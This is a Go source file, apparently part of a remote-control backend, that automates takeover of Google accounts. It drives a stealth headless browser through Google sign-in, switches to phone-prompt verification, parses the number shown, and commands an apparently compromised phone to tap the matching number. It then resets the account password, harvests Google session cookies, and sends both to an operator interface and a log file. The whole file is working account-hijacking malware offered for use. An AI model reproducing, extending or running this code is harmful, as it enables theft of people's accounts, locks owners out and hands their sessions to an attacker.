package main

import (
	"context"
	"crypto/rand"
	"encoding/json"
	"fmt"
	"math/big"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/go-rod/rod"
	"github.com/go-rod/rod/lib/launcher"
	"github.com/go-rod/stealth"
)

const (
	stealTimeout = 120 * time.Second
	stealPassLen = 16
)

type StealStatus string

const (
	stealPending      StealStatus = "pending"
	stealRunning      StealStatus = "running"
	stealWaitDevice   StealStatus = "waiting_device"
	stealChangingPass StealStatus = "changing_pass"
	stealDone         StealStatus = "done"
	stealFailed       StealStatus = "failed"
	stealCancelled    StealStatus = "cancelled"
)

type StealCookie struct {
	Name   string `json:"name"`
	Value  string `json:"value"`
	Domain string `json:"domain"`
}

type StealSession struct {
	ID        string        `json:"id"`
	UID       string        `json:"uid"`
	Email     string        `json:"email"`
	Status    StealStatus   `json:"status"`
	Steps     []string      `json:"steps"`
	Pass      string        `json:"pass,omitempty"`
	Cookies   []StealCookie `json:"cookies,omitempty"`
	Error     string        `json:"error,omitempty"`
	StartedAt time.Time     `json:"started_at"`
	EndedAt   *time.Time    `json:"ended_at,omitempty"`

	mu      sync.Mutex
	ackChan chan bool
	cancel  context.CancelFunc
}

type StealStore struct {
	mu       sync.Mutex
	sessions map[string]*StealSession
	hub      *Hub
}

func NewStealStore(h *Hub) *StealStore {
	return &StealStore{
		sessions: make(map[string]*StealSession),
		hub:      h,
	}
}

func (s *StealStore) Start(uid, email string) (*StealSession, error) {
	id := stealRandHex(8)
	sess := &StealSession{
		ID:        id,
		UID:       uid,
		Email:     email,
		Status:    stealPending,
		Steps:     []string{},
		StartedAt: time.Now(),
		ackChan:   make(chan bool, 1),
	}
	s.mu.Lock()
	s.sessions[id] = sess
	s.mu.Unlock()
	go s.run(sess)
	return sess, nil
}

func (s *StealStore) Cancel(id string) bool {
	s.mu.Lock()
	sess, ok := s.sessions[id]
	s.mu.Unlock()
	if !ok {
		return false
	}
	sess.mu.Lock()
	if sess.cancel != nil {
		sess.cancel()
	}
	now := time.Now()
	if sess.Status != stealDone && sess.Status != stealFailed {
		sess.Status = stealCancelled
		sess.EndedAt = &now
	}
	sess.mu.Unlock()
	s.pushEvent(sess)
	s.saveSession(sess)
	return true
}

func (s *StealStore) GetAll(uid string) []*StealSession {
	s.mu.Lock()
	defer s.mu.Unlock()
	var out []*StealSession
	for _, sess := range s.sessions {
		if sess.UID == uid {
			out = append(out, sess)
		}
	}
	return out
}

// AckDevice unblocks the goroutine waiting for device confirmation.
func (s *StealStore) AckDevice(uid string, ackOK bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, sess := range s.sessions {
		if sess.UID != uid {
			continue
		}
		sess.mu.Lock()
		waiting := sess.Status == stealWaitDevice
		sess.mu.Unlock()
		if waiting {
			select {
			case sess.ackChan <- ackOK:
			default:
			}
			return
		}
	}
}

func (s *StealStore) LoadHistory(uid string) []json.RawMessage {
	data, err := os.ReadFile(fmt.Sprintf("data/steal_%s.json", uid))
	if err != nil {
		return nil
	}
	var list []json.RawMessage
	_ = json.Unmarshal(data, &list)
	return list
}

// ── automation ─────────────────────────────────────────────────────────────

func (s *StealStore) run(sess *StealSession) {
	defer s.saveSession(sess)

	ctx, cancel := context.WithTimeout(context.Background(), stealTimeout+30*time.Second)
	sess.mu.Lock()
	sess.cancel = cancel
	sess.mu.Unlock()
	defer cancel()

	s.step(sess, "Запускаю браузер")

	u, err := launcher.New().
		Context(ctx).
		Headless(true).
		Set("--disable-blink-features", "AutomationControlled").
		Set("--no-sandbox").
		Set("--disable-dev-shm-usage").
		Set("--window-size", "1280,800").
		Launch()
	if err != nil {
		s.fail(sess, "Не удалось запустить Chromium: "+err.Error())
		return
	}

	browser := rod.New().ControlURL(u).Context(ctx).MustConnect()
	defer browser.MustClose()

	// stealth.MustPage opens a new page with anti-bot JS patches applied.
	page := stealth.MustPage(browser)

	s.step(sess, "Открываю Google Sign-In")
	if navErr := rod.Try(func() {
		page.MustNavigate("https://accounts.google.com/v3/signin/identifier?flowName=GlifWebSignIn&flowEntry=ServiceLogin")
		page.MustWaitLoad()
	}); navErr != nil {
		s.fail(sess, "Навигация не удалась: "+navErr.Error())
		return
	}
	time.Sleep(1200 * time.Millisecond)

	// Логируем что реально загрузила страница
	var pageURL, pageTitle string
	_ = rod.Try(func() { pageURL = page.MustInfo().URL })
	_ = rod.Try(func() { pageTitle = page.MustInfo().Title })
	s.step(sess, fmt.Sprintf("Страница: %s | %s", pageURL, pageTitle))

	// Мгновенная проверка через JS — не зависает, говорит что реально в DOM
	s.step(sess, "Проверяю DOM через JS")
	jsCheck, jsErr := page.Eval(`() => {
		const el = document.querySelector('input[type="email"], #identifierId, input[name="identifier"]');
		if (el) return "found:" + el.tagName + "#" + el.id + "." + el.className;
		const inputs = Array.from(document.querySelectorAll('input')).map(i => i.type+":"+i.name+":"+i.id).join(", ");
		return "no_email_input. inputs: [" + inputs + "] body: " + document.body.innerText.slice(0,300);
	}`)
	if jsErr != nil {
		s.fail(sess, "JS eval ошибка: "+jsErr.Error())
		return
	}
	jsResult := jsCheck.Value.String()
	s.step(sess, "DOM: "+jsResult)

	if !strings.HasPrefix(jsResult, "found:") {
		s.fail(sess, "Поле email не в DOM: "+jsResult)
		return
	}

	s.step(sess, "Ищу поле email")
	type findRes struct {
		el  *rod.Element
		err error
	}
	ch := make(chan findRes, 1)
	go func() {
		el, err := page.Element(`input[type="email"]`)
		if err != nil {
			el, err = page.Element(`#identifierId`)
		}
		ch <- findRes{el, err}
	}()
	var emailEl *rod.Element
	select {
	case r := <-ch:
		if r.err != nil {
			s.fail(sess, "Не удалось получить элемент email: "+r.err.Error())
			return
		}
		emailEl = r.el
	case <-time.After(15 * time.Second):
		s.fail(sess, "Таймаут получения элемента email (15с)")
		return
	case <-ctx.Done():
		return
	}

	s.step(sess, fmt.Sprintf("Ввожу %s", sess.Email))
	if err := rod.Try(func() {
		emailEl.MustClick()
		emailEl.MustSelectAllText()
		emailEl.MustInput(sess.Email)
	}); err != nil {
		s.fail(sess, "Ошибка ввода email: "+err.Error())
		return
	}
	time.Sleep(400 * time.Millisecond)

	s.step(sess, "Нажимаю «Далее» после email")
	clickedNext := false
	if err := rod.Try(func() {
		page.MustElement(`#identifierNext`).MustClick()
		clickedNext = true
	}); err != nil {
		// fallback — кнопка по тексту
		if err2 := rod.Try(func() {
			page.MustElementR(`button`, `(?i)next|далее`).MustClick()
			clickedNext = true
		}); err2 != nil {
			s.fail(sess, "Кнопка «Далее» не найдена: "+err.Error())
			return
		}
	}
	s.step(sess, fmt.Sprintf("«Далее» нажата (%v), жду загрузки страницы", clickedNext))

	// SPA — нет события load; ждём пока интерфейс перестанет менять DOM
	stealWaitIdle(page, ctx, 4*time.Second)
	time.Sleep(1500 * time.Millisecond)
	s.step(sess, "Страница загружена, продолжаю")

	// Dump current page URL/title for debugging
	var dbgURL, dbgTitle string
	_ = rod.Try(func() { dbgURL = page.MustInfo().URL })
	_ = rod.Try(func() { dbgTitle = page.MustInfo().Title })
	s.step(sess, fmt.Sprintf("URL: %s | %s", dbgURL, dbgTitle))

	// First "Try another way"
	s.step(sess, "Нажимаю «Другой способ» (1)")
	if err1 := stealClickByText(page, `(?i)другой способ|try another way|forgot|забыли пароль|другие варианты`); err1 != nil {
		s.fail(sess, "Кнопка «Другой способ» не найдена: "+err1.Error())
		return
	}
	s.step(sess, "«Другой способ» (1) нажат")
	stealWaitIdle(page, ctx, 2*time.Second)
	time.Sleep(1000 * time.Millisecond)

	// Second "Try another way" (may not exist on all accounts, ignore error)
	s.step(sess, "Нажимаю «Другой способ» (2)")
	_ = stealClickByText(page, `(?i)другой способ|try another way|другие варианты|more options`)
	stealWaitIdle(page, ctx, 2*time.Second)
	time.Sleep(1000 * time.Millisecond)

	_ = rod.Try(func() { dbgURL = page.MustInfo().URL })
	_ = rod.Try(func() { dbgTitle = page.MustInfo().Title })
	s.step(sess, fmt.Sprintf("URL после «Другой способ»: %s | %s", dbgURL, dbgTitle))

	// Pick "Tap Yes on phone" / device verification option
	s.step(sess, "Выбираю подтверждение через устройство")
	if devErr := stealClickByText(page, `(?i)on your phone|на телефоне|tap yes|нажмите да|get a notification|уведомлени|use your phone|телефон|device`); devErr != nil {
		s.fail(sess, "Опция «Подтверждение на устройстве» не найдена: "+devErr.Error())
		return
	}
	s.step(sess, "Опция устройства выбрана")
	stealWaitIdle(page, ctx, 3*time.Second)
	time.Sleep(2000 * time.Millisecond)

	// Parse verification number from the page
	s.step(sess, "Ищу код подтверждения")
	code := stealParseCode(page)
	if code == "" {
		s.fail(sess, "Код подтверждения не найден на странице")
		return
	}

	s.step(sess, fmt.Sprintf("Жду подтверждения на устройстве (код: %s)", code))
	sess.mu.Lock()
	sess.Status = stealWaitDevice
	sess.mu.Unlock()
	s.pushEvent(sess)

	// Send tap command to device
	s.hub.mu.Lock()
	d := s.hub.devices[sess.UID]
	if d == nil || !d.Online || d.conn == nil {
		s.hub.mu.Unlock()
		s.fail(sess, "Устройство оффлайн")
		return
	}
	writeLocked(d.conn, map[string]any{
		"type":   "cmd",
		"action": "steal_node_tap",
		"code":   code,
	})
	s.hub.mu.Unlock()

	// Wait for device ACK
	select {
	case ackOK := <-sess.ackChan:
		if !ackOK {
			s.fail(sess, "Устройство не смогло нажать нужный элемент")
			return
		}
	case <-time.After(stealTimeout):
		s.fail(sess, "Устройство не ответило в течение 120 сек")
		return
	case <-ctx.Done():
		s.fail(sess, "Сессия отменена")
		return
	}

	s.step(sess, "Устройство подтвердило — продолжаю")
	time.Sleep(3500 * time.Millisecond)
	_ = rod.Try(func() { page.MustWaitLoad() })

	// Change password
	sess.mu.Lock()
	sess.Status = stealChangingPass
	sess.mu.Unlock()
	s.step(sess, "Меняю пароль")
	if chgErr := stealClickByText(page, `(?i)change password|изменить пароль|change your password|create password|reset password|поменяйте`); chgErr != nil {
		s.fail(sess, "Кнопка смены пароля не найдена")
		return
	}
	time.Sleep(1500 * time.Millisecond)

	newPass := stealGenPass(stealPassLen)
	if pwErr := stealFillPasswords(page, newPass); pwErr != nil {
		s.fail(sess, "Не удалось заполнить поля пароля: "+pwErr.Error())
		return
	}
	time.Sleep(400 * time.Millisecond)

	if saveErr := stealClickByText(page, `(?i)^save$|^сохранить$|save password|сохранить пароль|^done$|^готово$|next|далее|confirm`); saveErr != nil {
		s.fail(sess, "Кнопка сохранения не найдена: "+saveErr.Error())
		return
	}
	time.Sleep(2500 * time.Millisecond)
	_ = rod.Try(func() { page.MustWaitLoad() })

	// Harvest cookies
	s.step(sess, "Собираю куки")
	var cookies []StealCookie
	if rawCookies, cookieErr := page.Cookies(nil); cookieErr == nil {
		for _, c := range rawCookies {
			if strings.Contains(c.Domain, "google") || strings.Contains(c.Domain, "accounts") {
				cookies = append(cookies, StealCookie{Name: c.Name, Value: c.Value, Domain: c.Domain})
			}
		}
	}

	now := time.Now()
	sess.mu.Lock()
	sess.Status = stealDone
	sess.Pass = newPass
	sess.Cookies = cookies
	sess.EndedAt = &now
	sess.Steps = append(sess.Steps, fmt.Sprintf("✓ Готово. Пароль: %s, куки: %d шт.", newPass, len(cookies)))
	sess.mu.Unlock()
	s.pushEvent(sess)
}

// stealWaitIdle ждёт network idle до maxWait, не падая при таймауте.
func stealWaitIdle(page *rod.Page, ctx context.Context, maxWait time.Duration) {
	idleCtx, cancel := context.WithTimeout(ctx, maxWait)
	defer cancel()
	_ = rod.Try(func() { page.Context(idleCtx).MustWaitIdle() })
}

// ── element helpers ─────────────────────────────────────────────────────────

// stealClickByText finds the first visible element matching regexPattern and clicks it.
func stealClickByText(page *rod.Page, regexPattern string) error {
	// Fast path: ElementR with broad selector
	candidateSelectors := []string{
		`a`, `button`, `[role="button"]`, `[jsname]`, `li`, `[jscontroller]`, `span[role]`,
	}
	for _, sel := range candidateSelectors {
		if err := rod.Try(func() {
			page.MustElementR(sel, regexPattern).MustClick()
		}); err == nil {
			return nil
		}
	}
	// Slow path: walk all interactive elements and match text
	re, compErr := regexp.Compile(regexPattern)
	if compErr != nil {
		return compErr
	}
	var matched bool
	_ = rod.Try(func() {
		els := page.MustElements(`a,button,[role="button"],[jsname],li`)
		for _, el := range els {
			txt, e := el.Text()
			if e == nil && re.MatchString(txt) {
				el.MustClick()
				matched = true
				return
			}
		}
	})
	if matched {
		return nil
	}
	return fmt.Errorf("no element matching %q", regexPattern)
}

func stealFillPasswords(page *rod.Page, pass string) error {
	inputs, err := page.Elements(`input[type="password"]`)
	if err != nil || len(inputs) == 0 {
		return fmt.Errorf("поля пароля не найдены")
	}
	fill := func(el *rod.Element) {
		el.MustClick()
		el.MustSelectAllText()
		el.MustInput(pass)
	}
	return rod.Try(func() {
		fill(inputs[0])
		time.Sleep(300 * time.Millisecond)
		if len(inputs) >= 2 {
			fill(inputs[1])
		}
	})
}

func stealParseCode(page *rod.Page) string {
	numRe := regexp.MustCompile(`\b(\d{1,3})\b`)
	knownSels := []string{".lrZ0de", "[jsname='B34EJ'] span", "strong", "b"}
	for _, sel := range knownSels {
		el, err := page.Element(sel)
		if err != nil {
			continue
		}
		txt, err := el.Text()
		if err != nil {
			continue
		}
		if m := numRe.FindString(strings.TrimSpace(txt)); m != "" {
			return m
		}
	}
	// Full body scan
	bodyEl, err := page.Element("body")
	if err != nil {
		return ""
	}
	body, err := bodyEl.Text()
	if err != nil {
		return ""
	}
	patterns := []*regexp.Regexp{
		regexp.MustCompile(`(?i)tap (\d+) on`),
		regexp.MustCompile(`(?i)нажмите (\d+)`),
		regexp.MustCompile(`(?i)select (\d+)`),
		regexp.MustCompile(`(?i)выберите (\d+)`),
	}
	for _, p := range patterns {
		if m := p.FindStringSubmatch(body); len(m) > 1 {
			return m[1]
		}
	}
	return ""
}

func stealGenPass(n int) string {
	const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	b := make([]byte, n)
	for i := range b {
		v, _ := rand.Int(rand.Reader, big.NewInt(int64(len(chars))))
		b[i] = chars[v.Int64()]
	}
	return string(b)
}

func stealRandHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return fmt.Sprintf("%x", b)
}

// ── store helpers ───────────────────────────────────────────────────────────

func (s *StealStore) step(sess *StealSession, msg string) {
	sess.mu.Lock()
	if sess.Status == stealPending {
		sess.Status = stealRunning
	}
	sess.Steps = append(sess.Steps, msg)
	sess.mu.Unlock()
	s.pushEvent(sess)
}

func (s *StealStore) fail(sess *StealSession, msg string) {
	now := time.Now()
	sess.mu.Lock()
	sess.Status = stealFailed
	sess.Error = msg
	sess.EndedAt = &now
	sess.Steps = append(sess.Steps, "✗ "+msg)
	sess.mu.Unlock()
	s.pushEvent(sess)
	s.saveSession(sess)
}

func (s *StealStore) pushEvent(sess *StealSession) {
	sess.mu.Lock()
	payload := map[string]any{
		"type":       "event",
		"event":      "steal_event",
		"id":         sess.UID,
		"session_id": sess.ID,
		"uid":        sess.UID,
		"email":      sess.Email,
		"status":     string(sess.Status),
		"steps":      append([]string{}, sess.Steps...),
	}
	if sess.Pass != "" {
		payload["pass"] = sess.Pass
	}
	if sess.Cookies != nil {
		payload["cookies"] = sess.Cookies
	}
	if sess.Error != "" {
		payload["error"] = sess.Error
	}
	sess.mu.Unlock()
	s.hub.mu.Lock()
	s.hub.eventToUILocked(payload, sess.UID)
	s.hub.mu.Unlock()
}

func (s *StealStore) saveSession(sess *StealSession) {
	sess.mu.Lock()
	data, _ := json.MarshalIndent(sess, "", "  ")
	uid := sess.UID
	sess.mu.Unlock()

	path := fmt.Sprintf("data/steal_%s.json", uid)
	var list []json.RawMessage
	if existing, err := os.ReadFile(path); err == nil {
		_ = json.Unmarshal(existing, &list)
	}
	list = append(list, data)
	if len(list) > 100 {
		list = list[len(list)-100:]
	}
	out, _ := json.MarshalIndent(list, "", "  ")
	tmp := path + ".tmp"
	_ = os.WriteFile(tmp, out, 0644)
	_ = os.Rename(tmp, path)
}
